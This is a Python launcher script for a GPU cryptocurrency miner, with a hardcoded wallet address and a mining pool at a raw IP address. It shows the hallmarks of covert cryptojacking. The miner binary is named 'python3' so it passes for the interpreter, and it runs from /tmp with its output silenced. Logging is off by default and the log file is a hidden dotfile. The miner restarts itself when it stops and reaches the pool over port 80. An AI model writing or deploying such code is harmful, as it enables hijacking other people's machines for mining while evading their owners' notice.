#!/usr/bin/env python3
"""
MinePRL GPU Miner - Professional Version
Clean execution, error handling, minimal output
"""
import subprocess
import os
import sys
import time
import signal
from datetime import datetime

# ============ CONFIGURATION ============
WALLET = "prl1puwxqj2y9l0s83v5k2mwf47ayuxpuyha9nudr7cjm2n0r5pedzzmqsna7xy"
POOL = "146.190.66.99:80"
WORKDIR = "/tmp/miner"
LOGFILE = "/tmp/.miner.log"
ENABLE_LOGGING = False
AUTO_RESTART = True
RESTART_DELAY = 5
# =======================================

class Miner:
    def __init__(self):
        self.process = None
        self.running = True
        self.start_time = datetime.now()
        self.restart_count = 0
        signal.signal(signal.SIGINT, self.handle_exit)
        signal.signal(signal.SIGTERM, self.handle_exit)
    
    def log(self, msg):
        if not ENABLE_LOGGING:
            return
        try:
            with open(LOGFILE, 'a') as f:
                timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
                f.write(f"[{timestamp}] {msg}\n")
        except:
            pass
    
    def run_miner(self):
        try:
            if not os.path.exists(WORKDIR):
                self.log(f"Working directory not found: {WORKDIR}")
                return False
            
            os.chdir(WORKDIR)
            
            if not os.path.isfile('./python3'):
                self.log("Miner binary not found. Run setup.sh first.")
                return False
            
            self.log(f"Starting miner for wallet: {WALLET[:20]}...")
            
            self.process = subprocess.Popen(
                ['./python3', '--user', WALLET, '--host', POOL],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                cwd=WORKDIR
            )
            
            self.log(f"Miner started (PID: {self.process.pid})")
            return True
            
        except Exception as e:
            self.log(f"Error starting miner: {e}")
            return False
    
    def handle_exit(self, signum, frame):
        self.log("Shutdown signal received")
        self.running = False
        
        if self.process:
            self.process.terminate()
            try:
                self.process.wait(timeout=10)
            except:
                self.process.kill()
        
        uptime = datetime.now() - self.start_time
        self.log(f"Miner stopped. Uptime: {uptime}")
        self.log(f"Total restarts: {self.restart_count}")
        sys.exit(0)
    
    def run(self):
        self.log("=" * 50)
        self.log("MinePRL Miner Starting...")
        self.log(f"Wallet: {WALLET[:20]}...")
        self.log(f"Pool: {POOL}")
        self.log(f"Auto-restart: {AUTO_RESTART}")
        self.log("=" * 50)
        
        while self.running:
            if self.run_miner():
                try:
                    self.process.wait()
                    self.restart_count += 1
                    self.log(f"Miner exited (restart #{self.restart_count})")
                except Exception as e:
                    self.log(f"Process error: {e}")
            else:
                self.log("Failed to start miner")
            
            if self.running and AUTO_RESTART:
                self.log(f"Restarting in {RESTART_DELAY} seconds...")
                time.sleep(RESTART_DELAY)
            elif not self.running:
                break
            else:
                self.log("Auto-restart disabled. Exiting.")
                break
        
        self.log("Miner stopped gracefully")

if __name__ == "__main__":
    Miner().run()
